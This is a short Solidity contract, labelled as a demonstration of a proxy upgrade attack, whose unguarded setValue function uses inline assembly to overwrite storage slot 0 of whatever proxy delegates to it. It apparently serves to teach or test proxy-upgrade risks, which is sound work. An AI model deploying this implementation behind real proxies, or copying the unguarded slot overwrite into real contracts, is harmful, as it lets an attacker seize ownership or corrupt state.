// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

/**
 * @title MaliciousImplementation - Demonstrates Proxy Upgrade Attack
 * @dev This malicious implementation can overwrite storage slot 0
 */
contract MaliciousImplementation {
    // This malicious function overwrites storage slot 0 with a custom value
    function setValue(bytes32 _value) external {
        assembly {
            sstore(0, _value)
        }
    }
    
    function getValue() external view returns (bytes32) {
        bytes32 value;
        assembly {
            value := sload(0)
        }
        return value;
    }
}


